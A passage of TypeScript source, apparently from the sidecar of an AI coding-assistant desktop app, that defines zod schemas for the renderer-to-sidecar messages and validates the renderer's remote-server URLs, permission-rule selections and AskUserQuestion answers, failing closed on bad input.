  accountId: accountIdSchema(),
  provider: z.enum(['anthropic', 'openai']).optional(),
  expectedLoginGeneration: z.number().int().nonnegative().max(Number.MAX_SAFE_INTEGER).optional(),
}))

const accountProfileDeletedMessageSchema = lazySchema(() => z.object({
  type: z.literal('account.profileDeleted'),
  requestId: accountRequestIdSchema(),
  accountId: accountIdSchema(),
}))

const accountProfileSignedOutMessageSchema = lazySchema(() => z
  .object({
    type: z.literal('account.profileSignedOut'),
    requestId: accountRequestIdSchema(),
    operationId: accountRequestIdSchema(),
    accountId: accountIdSchema(),
    oldCredentialGeneration: accountCredentialGenerationSchema(),
    signedOutLifecycleGeneration: accountCredentialGenerationSchema(),
    outcome: z.enum(['committed', 'already_committed', 'cleanup_pending']),
    lifecycleState: z.literal('signed_out'),
  })
  .strict())

/**
 * P4-15 — sidecar-LOCAL schema for the workspace-trust accept verb (protocol.ts:
 * WORKSPACE_TRUST_VERB_TYPES). App-owned, NOT part of the engine's shared schema.
 * Structural only: shape + a bounded `requestId`. There is NO path field — HC1:
 * the sidecar trusts only its OWN spawn cwd, never a renderer-supplied directory.
 */
const workspaceTrustMessageSchema = lazySchema(() => z.object({
  type: z.literal('workspace.trust'),
  requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
}))

/**
 * Sidecar-LOCAL schema for the context-breakdown request (protocol.ts:
 * CONTEXT_BREAKDOWN_VERB_TYPES). App-owned, NOT part of the engine's shared
 * schema. Structural only, and there is nothing else to check: the frame carries
 * no renderer-authored state at all — the analysis reads engine-side session
 * state exclusively — so a bounded `requestId` is the whole surface.
 */
/**
 * Minimum gap between two real context analyses. Chosen against what the analysis
 * costs (a whole-transcript read plus ~10 token counts), not against how fast the
 * numbers move — they can only change when a turn completes.
 */
const CONTEXT_BREAKDOWN_MIN_INTERVAL_MS = 15_000

const contextBreakdownMessageSchema = lazySchema(() => z.object({
  type: z.literal('context-breakdown.request'),
  requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
}))

/**
 * P4-8b — sidecar-LOCAL schema for the task-control STOP verb (protocol.ts:
 * TASK_CONTROL_VERB_TYPES). App-owned, NOT part of the engine's shared schema.
 * Structural only: shape + a bounded `requestId` + a bounded `taskId`. The
 * BUSINESS validation (does the task exist, is it running, is its type stoppable)
 * is the engine `stopTask`'s own concern in the domain — the boundary checks shape
 * only, never trusting the frame. A non-string/absent `taskId` is rejected here
 * fail-closed before the domain runs any kill.
 */
const taskControlVerbMessageSchema = lazySchema(() => z.discriminatedUnion('type', [
  z.object({
    type: z.literal('task.stop'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
    taskId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  }),
  // The dismiss half carries the SAME renderer-authored surface (a target id and
  // nothing else); which of the two verbs is legal for a given task is the
  // domain's live-store business check, never the boundary's.
  z.object({
    type: z.literal('task.dismiss'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
    taskId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  }),
  z.object({
    type: z.literal('task.background'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  }),
  z.object({
    type: z.literal('task.background.one'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
    toolUseId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  }),
]))

/**
 * D1b — sidecar-LOCAL schema for the prompt-recall verb (protocol.ts:
 * PROMPT_RECALL_VERB_TYPES). App-owned, NOT part of the engine's shared schema.
 * The verb carries no parameters at all, so this is shape + a bounded
 * `requestId`; WHAT gets recalled is decided entirely server-side from the live
 * queue. Same posture as `context-breakdown.request`.
 */
const promptRecallMessageSchema = lazySchema(() => z.object({
  type: z.literal('prompt.recall'),
  requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  recoveredPromptId: z.string().uuid().optional(),
  discard: z.literal(true).optional(),
}).strict().refine(message => !message.discard || message.recoveredPromptId !== undefined, {
  message: 'Removing saved input requires its recovery identity',
}))

const promptForceMessageSchema = lazySchema(() => z.object({
  type: z.literal('prompt.force'),
  requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  promptId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
}))

/**
 * D1b — what the user is told about a recall, and nothing more. The ordinary
 * outcome is silent at the renderer (the message reappearing in the composer is
 * the whole story, the D5 refused-submit precedent), so these strings exist for
 * the case that contradicts what the user just did.
 */
function promptRecallMessage(
  recalled: number,
  alreadyDelivered: number,
): string {
  if (alreadyDelivered === 0) {
    return recalled === 0 ? 'Nothing was waiting.' : 'Took the message back.'
  }
  if (recalled === 0) {
    return alreadyDelivered === 1
      ? 'That message already went to the model.'
      : 'Those messages already went to the model.'
  }
  return alreadyDelivered === 1
    ? '1 message already went to the model, so it stayed.'
    : `${alreadyDelivered} messages already went to the model, so they stayed.`
}

function isTopLevelDisplayMessage(message: SDKMessage): boolean {
  return (message.type === 'user' || message.type === 'assistant') &&
    !(typeof message.parent_tool_use_id === 'string' && message.parent_tool_use_id.length > 0)
}

/** Recovery feedback distinguishes a complete prefix from one that can grow. */
function loadEarlierMessage(added: number, complete: boolean): string {
  if (added === 0) {
    return complete
      ? 'No earlier messages to load.'
      : 'No earlier messages could be loaded.'
  }
  return complete
    ? 'Earlier messages loaded.'
    : 'Earlier messages loaded. Some older ones are still out of reach.'
}

/**
 * P4-24c — sidecar-LOCAL schema for the composer run-control set verbs (protocol.ts:
 * RUN_CONTROL_VERB_TYPES). App-owned, NOT part of the engine's shared schema.
 * Structural only: shape + a bounded `requestId` + a bounded value/selection. The
 * BUSINESS validation (is `model` a real option, is `effort` a valid level) is the
 * engine setter's own concern in the domain — the boundary checks shape only, never
 * trusting the frame. A non-string model/effort or non-boolean `active` is rejected
 * here fail-closed before the domain runs any setter.
 */
const runControlVerbMessageSchema = lazySchema(() => z.discriminatedUnion('type', [
  z.object({
    type: z.literal('model.set'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
    model: z.string().min(1).max(MAX_TEXT_FIELD_CHARS).nullable(),
  }),
  z.object({
    type: z.literal('effort.set'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
    effort: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  }),
  z.object({
    type: z.literal('persistent.set'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
    active: z.boolean(),
  }),
  z.object({
    type: z.literal('fast.set'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
    active: z.boolean(),
  }),
]))

/**
 * P4-6b — sidecar-LOCAL schema for the session-action verbs (protocol.ts:
 * SESSION_ACTION_VERB_TYPES). App-owned, NOT part of the engine's shared schema.
 * Structural only: shape + a bounded `requestId` + (rename) a bounded `title`. The
 * SEMANTIC checks (title non-empty after trim; the fork/render succeed) are the
 * domain's concern — the boundary checks shape only, never trusting the frame. A
 * non-string or over-long title, or a missing requestId, is rejected here
 * fail-closed before the domain runs any engine op. Export/branch carry no params.
 */
const sessionActionVerbMessageSchema = lazySchema(() => z.discriminatedUnion('type', [
  z.object({
    type: z.literal('session.rename'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
    title: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  }),
  z.object({
    type: z.literal('session.export'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  }),
  z.object({
    type: z.literal('session.branch'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
  }),
  z.object({
    type: z.literal('session.editFromMessage'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
    userMessageId: z
      .string()
      .regex(
        /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{0,12}$/i,
      ),
  }),
  z.object({
    type: z.literal('session.branchFromMessage'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
    userMessageId: z
      .string()
      .regex(
        /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{0,12}$/i,
      ),
  }),
  // P4-29 tag: unlike `title`, an EMPTY string is meaningful here — it is the
  // engine's own remove form (`src/commands/tag/tag.tsx:141`) — so the bound is
  // length-only. Trimming stays a domain concern, as with rename.
  z.object({
    type: z.literal('session.tag'),
    requestId: z.string().min(1).max(MAX_TEXT_FIELD_CHARS),
    tag: z.string().max(MAX_TEXT_FIELD_CHARS),
  }),
]))

/**
 * P4-13 — sidecar-LOCAL schemas for the RemoteSettings verbs (protocol.ts:
 * REMOTE_VERB_TYPES). App-owned, NOT part of the engine's shared schema.
 * Structural only: shape + bounds; the domain re-derives everything else
 * (the real bridge flag, the real cwd) rather than trusting the frame.
 */
const remoteRequestIdSchema = lazySchema(() => z.string().min(1).max(MAX_TEXT_FIELD_CHARS))

/**
 * `serverUrl` is the one renderer-authored string this boundary turns into a
 * real outbound request from the PRIVILEGED sidecar: the domain hands it to
 * `createDirectConnectSession`, which POSTs `{cwd}` to `${serverUrl}/sessions`
 * (`src/server/createDirectConnectSession.ts`). A length-only bound therefore
 * gave a compromised renderer exactly the egress channel SECURITY-MINIMUM T3
 * relies on `connect-src 'self'` to deny, plus the session cwd. Validate the
 * shape HERE, at the trust boundary, never in the domain (§2 R2):
 *
 *   - it must parse as an absolute URL;
 *   - `http:`/`https:` only. That is what `fetch` accepts, so nothing that
 *     could ever have worked is lost;
 *   - no embedded `user:pass@` credentials — they would ride the request;
 *   - no query and no fragment. The engine appends `/sessions` to this exact
 *     string, so neither can be meaningful here, and both are free-form
 *     attacker-controlled capacity;
 *   - a non-empty host.
 *
 * What is deliberately NOT decided here: which HOSTS are reachable (loopback
 * only? an operator-configured list?). That is a product decision, so this
 * closes the shape hole without inventing a policy.
 */
function isAllowedRemoteServerUrl(raw: string): boolean {
  let url: URL
  try {
    url = new URL(raw)
  } catch {
    return false
  }
  if (url.protocol !== 'http:' && url.protocol !== 'https:') return false
  if (url.username !== '' || url.password !== '') return false
  if (url.search !== '' || url.hash !== '') return false
  return url.hostname !== ''
}

const remoteServerUrlSchema = lazySchema(() => z
  .string()
  .min(1)
  .max(MAX_TEXT_FIELD_CHARS)
  .refine(isAllowedRemoteServerUrl, {
    message:
      'Enter an http or https address with no username, password, query, or fragment.',
  }))

const remoteVerbMessageSchema = lazySchema(() => z.discriminatedUnion('type', [
  z.object({
    type: z.literal('remoteSettings.bridgeToggle'),
    requestId: remoteRequestIdSchema(),
    enable: z.boolean(),
  }),
  z.object({
    type: z.literal('remoteSettings.directConnect'),
    requestId: remoteRequestIdSchema(),
    serverUrl: remoteServerUrlSchema(),
  }),
]))

/**
 * P4-19 — sidecar-LOCAL schema for the settings write verb (protocol.ts:
 * SETTINGS_VERB_TYPES). App-owned, NOT part of the engine's shared schema.
 * Structural only: shape + editable-source enum + bounded key/value. The
 * per-KEY value-type match (boolean vs enum vs int) and the write-vs-CLEAR
 * discrimination are enforced separately by `validateEditableSettingWrite` at
 * the boundary (handleSettingsVerb), and the domain re-checks all three as the
 * last gate before disk. `source` is the closed editable-layer enum — policy/flag
 * can never be named here.
 */
const settingsRequestIdSchema = lazySchema(() => z.string().min(1).max(MAX_TEXT_FIELD_CHARS))
const settingsKeySchema = lazySchema(() => z.string().min(1).max(MAX_TEXT_FIELD_CHARS))
// P4-41 — `null` is admitted as the CLEAR request (remove the key from the
// layer), never as a value. It is structurally outside the scalar union above,
// so the two can never be confused here or downstream; `validateEditableSettingWrite`
// is the one place that branches on it.
const settingsValueSchema = lazySchema(() => z.union([
  z.boolean(),
  z.string().max(MAX_TEXT_FIELD_CHARS),
  z.number(),
  z.null(),
]))

const settingsVerbMessageSchema = lazySchema(() => z.discriminatedUnion('type', [
  z.object({
    type: z.literal('settings.setValue'),
    requestId: settingsRequestIdSchema(),
    source: z.enum([...EDITABLE_SETTING_SOURCES]),
    key: settingsKeySchema(),
    value: settingsValueSchema(),
  }),
]))

/**
 * C3 — convert the engine's live `ToolPermissionContext` into the wire
 * snapshot (PERMISSION-BOUNDARY.md §4). Pure JSON POJO: the context's
 * `additionalWorkingDirectories` is a Map, which `checkJsonSafe` fail-closes
 * on, so it becomes an entries array here. Rule lists are copied so the frame
 * never aliases live engine state. Faithfulness rule: this is the ONLY place
 * a snapshot is built, and its input is always the engine's own context
 * object — never a renderer-side reconstruction.
 */
export function buildPermissionContextSnapshot(
  context: ToolPermissionContext,
  displayFacts: PermissionDisplayFacts = {
    managedRulesOnly: false,
    permissionClassifierEnabled: false,
  },
): PermissionContextSnapshot {
  const additionalWorkingDirectories: Array<{ path: string; source: string }> =
    []
  context.additionalWorkingDirectories.forEach(
    (entry: { path: string; source: string }) => {
      additionalWorkingDirectories.push({
        path: entry.path,
        source: entry.source,
      })
    },
  )
  return {
    mode: context.mode,
    ...(context.prePlanMode ? { prePlanMode: context.prePlanMode } : {}),
    alwaysAllowRules: cloneRulesBySource(context.alwaysAllowRules),
    alwaysDenyRules: cloneRulesBySource(context.alwaysDenyRules),
    alwaysAskRules: cloneRulesBySource(context.alwaysAskRules),
    ruleMetadata: [
      ...buildRuleMetadata('allow', context.alwaysAllowRules),
      ...buildRuleMetadata('deny', context.alwaysDenyRules),
      ...buildRuleMetadata('ask', context.alwaysAskRules),
    ],
    managedRulesOnly: displayFacts.managedRulesOnly,
    permissionClassifierEnabled: displayFacts.permissionClassifierEnabled,
    additionalWorkingDirectories,
    isBypassPermissionsModeAvailable: context.isBypassPermissionsModeAvailable,
  }
}

function buildRuleMetadata(
  behavior: 'allow' | 'deny' | 'ask',
  rules: ToolPermissionRulesBySource,
): PermissionContextSnapshot['ruleMetadata'] {
  return Object.entries(rules).flatMap(([source, ruleStrings]) =>
    (ruleStrings ?? []).map(rule => {
      const content = permissionRuleValueFromString(rule).ruleContent
      const matchType =
        content === undefined
          ? 'exact'
          : content.endsWith(':*')
            ? 'prefix'
            : content.includes('*')
              ? 'wildcard'
              : 'exact'
      return { behavior, source, rule, matchType }
    }),
  )
}

function cloneRulesBySource(
  rules: ToolPermissionRulesBySource,
): Record<string, string[]> {
  const result: Record<string, string[]> = {}
  for (const [source, ruleStrings] of Object.entries(rules)) {
    if (ruleStrings) {
      result[source] = [...ruleStrings]
    }
  }
  return result
}

type SuggestionSelectionResult =
  | { ok: true; updates: PermissionUpdate[] }
  | { ok: false; reason: string }

/**
 * C1 — validate a renderer "always allow" selection (PERMISSION-BOUNDARY.md).
 * The renderer may request durable permission updates ONLY by selecting, by
 * index, among the `permission_suggestions` the ENGINE minted on this exact
 * pending request. Anything else — a selection on a deny, a non-array, a
 * non-integer / negative / out-of-range index, a duplicate, an oversize list,
 * or a request that minted no suggestions — is rejected fail-closed (error
 * frame, request stays pending). The returned updates are the engine's own
 * objects (the caller clones before use); the renderer never authors rule
 * content, so T6b's guarantee is preserved.
 */
function validateSuggestionSelection(
  rawMessage: unknown,
  behavior: AppPermissionResponse['behavior'],
  request: AppPermissionRequest['request'],
): SuggestionSelectionResult {
  const raw = (
    rawMessage as { response?: { applySuggestions?: unknown } } | null
  )?.response?.applySuggestions
  if (raw === undefined) {
    return { ok: true, updates: [] }
  }
  if (behavior !== 'allow') {
    return { ok: false, reason: 'applySuggestions is only valid on an allow' }
  }
  if (!Array.isArray(raw)) {
    return { ok: false, reason: 'applySuggestions must be an array of indices' }
  }
  if (raw.length === 0) {
    return { ok: true, updates: [] }
  }
  if (raw.length > MAX_SUGGESTION_SELECTIONS) {
    return {
      ok: false,
      reason: `applySuggestions exceeds ${MAX_SUGGESTION_SELECTIONS} entries`,
    }
  }
  // Runtime-narrow the engine-typed field: the request came from the engine,
  // but the boundary stays defensive about shape (same posture as
  // extractGatedToolInput).
  const suggestions = request.permission_suggestions
  if (!Array.isArray(suggestions) || suggestions.length === 0) {
    return {
      ok: false,
      reason: 'request has no permission_suggestions to select from',
    }
  }
  const seen = new Set<number>()
  const updates: PermissionUpdate[] = []
  for (const value of raw) {
    if (
      typeof value !== 'number' ||
      !Number.isInteger(value) ||
      value < 0 ||
      value >= suggestions.length
    ) {
      return {
        ok: false,
        reason: 'applySuggestions contains an invalid or out-of-range index',
      }
    }
    if (seen.has(value)) {
      return { ok: false, reason: 'applySuggestions contains a duplicate index' }
    }
    seen.add(value)
    updates.push(suggestions[value] as PermissionUpdate)
  }
  return { ok: true, updates }
}

/**
 * Pull the tool input the engine actually gated out of the raw permission
 * request, so T6 can compare it against the renderer's `updatedInput`. The
 * request is an `SDKControlPermissionRequest`; the gated tool input lives at
 * `request.input` (mirrors `PermissionPromptTool.inputSchema` — `{ tool_name,
 * input, tool_use_id }`). Returns undefined if the shape is unexpected, in which
 * case T6 falls back to allowing an empty `updatedInput` only.
 */
function extractGatedToolInput(
  request: import('../../src/app-runtime/sessionEvents.js').AppPermissionRequest['request'],
): Record<string, unknown> | undefined {
  const candidate = request as { input?: unknown }
  if (
    candidate.input !== null &&
    typeof candidate.input === 'object' &&
    !Array.isArray(candidate.input)
  ) {
    return candidate.input as Record<string, unknown>
  }
  return undefined
}

type AskUserQuestionReconstructResult =
  | {
      ok: true
      answers: Record<string, string>
      annotations: Record<string, { notes: string }>
      selections: QuestionSelection[]
    }
  | { ok: false; reason: string }

/** One engine-minted question, defensively narrowed from the gated input. */
type NarrowedGatedQuestion = {
  question: string
  options: string[] // option labels, in engine order
  descriptions: string[]
  previews: (string | undefined)[]
  multiSelect: boolean
}

/**
 * Narrow the gated AskUserQuestion input's `questions` into the minimal shape
 * the answer reconstruction needs, defensively (the request came from the
 * engine, but the boundary stays defensive about shape — same posture as
 * `extractGatedToolInput`). Returns undefined if the shape is unexpected.
 *
 * Duplicate question TEXT counts as unexpected: the reconstruction below keys
 * the tool's answer map by that text, so two identically-worded questions would
 * pass the arity check, each validate, and then collapse onto one entry — the
 * engine receiving a partially answered tool result while the boundary reported
 * success. The engine also enforces unique question texts; fail closed here
 * for malformed gated input (surfaces as the existing `bad_request`).
 */
function narrowGatedQuestions(
  gatedInput: Record<string, unknown> | undefined,
): NarrowedGatedQuestion[] | undefined {
  const raw = gatedInput?.questions
  if (!Array.isArray(raw)) return undefined
  const questions: NarrowedGatedQuestion[] = []
  const seenQuestions = new Set<string>()
  for (const entry of raw) {
    if (typeof entry !== 'object' || entry === null) return undefined
    const record = entry as Record<string, unknown>
    if (typeof record.question !== 'string') return undefined
    if (seenQuestions.has(record.question)) return undefined
    seenQuestions.add(record.question)
    if (!Array.isArray(record.options)) return undefined
    const options: string[] = []
    const descriptions: string[] = []
    const previews: (string | undefined)[] = []
    for (const option of record.options) {
      if (typeof option !== 'object' || option === null) return undefined
      const label = (option as Record<string, unknown>).label
      if (typeof label !== 'string') return undefined
      options.push(label)
      const description = (option as Record<string, unknown>).description
      if (typeof description !== 'string') return undefined
      descriptions.push(description)
      const preview = (option as Record<string, unknown>).preview
      if (preview !== undefined && typeof preview !== 'string') return undefined
      previews.push(typeof preview === 'string' ? preview : undefined)
    }
    questions.push({
      question: record.question,
      options,
      descriptions,
      previews,
      multiSelect: record.multiSelect === true,
    })
  }
  return questions
}

/**
 * C5 (P4-20, ASK-USER-QUESTION-ANSWER.md) — reconstruct the tool's
 * `answers: Record<questionText, answerString>` from a renderer answer frame,
 * validated against the ENGINE's own gated questions. Option indices are
 * resolved to the engine's own labels (C1 byte-fidelity); the built-in "Other…"
 * freeform text and option notes are bounded renderer-authored, model-visible
 * text only. Fail-closed on any structural mismatch; the request stays pending.
 */
export function reconstructAskUserQuestionAnswers(
  gatedInput: Record<string, unknown> | undefined,
  answers: AskUserQuestionAnswerMessage['answers'],
): AskUserQuestionReconstructResult {
  const questions = narrowGatedQuestions(gatedInput)
  if (!questions) {
    return { ok: false, reason: 'gated AskUserQuestion input has no questions' }
  }
  if (answers.length !== questions.length) {
    return {
      ok: false,
      reason: 'answers length does not match the questions asked',
    }
  }

  const map: Record<string, string> = Object.create(null)
  const annotations: Record<string, { notes: string }> = Object.create(null)
  const selections: QuestionSelection[] = []
  for (let qi = 0; qi < questions.length; qi++) {
    const question = questions[qi]!
    const answer = answers[qi]!
    const other = answer.other?.trim()
    const hasOther = other !== undefined && other.length > 0
    const indices = answer.optionIndices

    // Every index must select a real, distinct engine-minted option.
    const seen = new Set<number>()
    for (const index of indices) {
      if (!Number.isInteger(index) || index < 0 || index >= question.options.length) {
        return {
          ok: false,
          reason: `option index ${index} is out of range for question ${qi}`,
        }
      }
      if (seen.has(index)) {
        return {
          ok: false,
          reason: `duplicate option index ${index} for question ${qi}`,
        }
      }
      seen.add(index)
    }

    const noted = new Set<number>()
    for (const note of answer.notes ?? []) {
      if (!seen.has(note.optionIndex) || noted.has(note.optionIndex)) {
        return {
          ok: false,
          reason: `note must reference a distinct selected option for question ${qi}`,
        }
      }
      noted.add(note.optionIndex)
    }
    // Use selection order, not wire note order, and only engine-owned labels.
    const notes = indices.flatMap(index => {
      const note = answer.notes?.find(note => note.optionIndex === index)
      return note ? [`${question.options[index]}: ${note.text}`] : []
    })
    if (notes.length > 0) annotations[question.question] = { notes: notes.join('\n') }

    const componentCount = indices.length + (hasOther ? 1 : 0)
    if (componentCount === 0) {
      return { ok: false, reason: `question ${qi} has no answer` }
    }
    // Single-select accepts at most one component total (one option OR the
    // freeform), mirroring the tool's own UI cardinality; multi-select joins.
    if (!question.multiSelect && componentCount > 1) {
      return {
        ok: false,
        reason: `question ${qi} is single-select but got multiple answers`,
      }
    }

    // Labels from the ENGINE (index selection), freeform from the bounded wire,
    // joined ", " per the tool's outputSchema (multi answers comma-separated).
    const parts = indices.map(index => question.options[index]!)
    if (hasOther) parts.push(other)
    map[question.question] = parts.join(', ')
    selections.push(reconstructQuestionSelection('', qi, {
      question: question.question,
      multiSelect: question.multiSelect,
      options: question.options.map((label, i) => ({ label, description: question.descriptions[i]!, ...(question.previews[i] !== undefined ? { preview: question.previews[i] } : {}) })),
    }, answer))
  }

  return { ok: true, answers: map, annotations, selections }
}

/** Structural deep equality for JSON-shaped values (T6 echo check). */
function deepEqual(a: unknown, b: unknown): boolean {
  if (a === b) return true
  if (typeof a !== typeof b) return false
  if (a === null || b === null) return a === b
  if (typeof a !== 'object') return false

  const aArr = Array.isArray(a)
  const bArr = Array.isArray(b)
  if (aArr !== bArr) return false

  if (aArr && bArr) {
    if (a.length !== b.length) return false
    return a.every((item, i) => deepEqual(item, b[i]))
  }

  const aObj = a as Record<string, unknown>
  const bObj = b as Record<string, unknown>
  const aKeys = Object.keys(aObj)
  const bKeys = Object.keys(bObj)
  if (aKeys.length !== bKeys.length) return false
  return aKeys.every(key => key in bObj && deepEqual(aObj[key], bObj[key]))
}
